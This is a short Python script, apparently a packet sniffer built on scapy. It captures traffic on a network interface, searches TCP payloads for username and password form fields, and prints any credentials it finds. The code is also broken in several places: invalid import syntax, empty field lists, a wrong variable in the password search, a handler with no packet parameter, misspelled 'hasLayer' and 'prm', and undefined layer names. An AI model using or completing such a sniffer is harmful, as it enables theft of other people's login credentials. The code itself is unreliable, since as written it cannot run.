from scapy.all as scapy
from urllib import parse
import re

from scapy.sendrecv import sniff

iface = "eth0"

def get_login_pass(body):
    user = None
    password = None

    userfeilds = []
    passfeilds = []
    for login in userfeilds:
        login_re = re.search('%s=[^&]+' % login, body, re.IGNORECASE)
        if login_re:
            user=login_re.group()
    for passfield in passfeilds:
        passfield_re = re.search('%s=[^&]+' % login, body, re.IGNORECASE)
        if passfield_re:
            password = passfield_re.group()
    if user and password:
        return (user,password)

def pkt_parser():
    if packet.hasLayer(TCP) and packet.hasLayer(Raw) and packet.hasLayer(IP):
        body = str(packet[TCP].payload)
        userpass = get_login_pass(body)
        if userpass != None:
            print(parse.unquote(userpass[0]))
            print(parse.unquote(userpass[1]))
try:
    sniff(iface=iface, prm=pkt_parser, store=0)
except KeyboardInterrupt :
    print("Exiting")
    exit(0)
